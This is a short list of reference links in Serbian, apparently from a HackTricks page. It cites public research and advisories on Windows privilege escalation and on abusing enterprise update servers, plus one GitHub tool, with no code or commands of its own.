- [38] [SpecterOps – pretvaranje poslovnih servera za ažuriranje u fabrike zadnjih vrata (0_o) – 1. deo](https://specterops.io/blog/2026/08/05/turning-enterprise-update-servers-into-backdoor-factories-part-1/)
- [39] [SpecterOps – pretvaranje poslovnih servera za ažuriranje u fabrike zadnjih vrata (0_o) – 2. deo](https://specterops.io/blog/2026/08/05/turning-enterprise-update-servers-into-backdoor-factories-part-2/)
- [40] [bagelByt3s – NotWSUSPicious](https://github.com/bagelByt3s/NotWSUSPicious)
- [41] [Exodus Intelligence – eskalacija privilegija brisanjem fascikle Windows Installera](https://blog.exodusintel.com/2026/07/06/microsoft-windows-installer-folder-delete-privilege-escalation/)
- [42] [Microsoft Security Response Center – CVE-2025-27727](https://msrc.microsoft.com/update-guide/vulnerability/CVE-2025-27727)
- [43] [MDSec – potpuno prisećanje: vraćanje sopstvenim tragom do NT AUTHORITY\SYSTEM](https://www.mdsec.co.uk/2026/02/total-recall-retracing-your-steps-back-to-nt-authoritysystem/)
- [44] [NCC Group – bezbednosno obaveštenje o eskalaciji privilegija preko pomeraja u deljenoj memoriji Windows MIDI Services](https://nccgroup.com/research/technical-advisory-microsoft-windows-midi-service-module-escalation-of-privileges-cve-2026-62688)
{{#include ../../banners/hacktricks-training.md}}
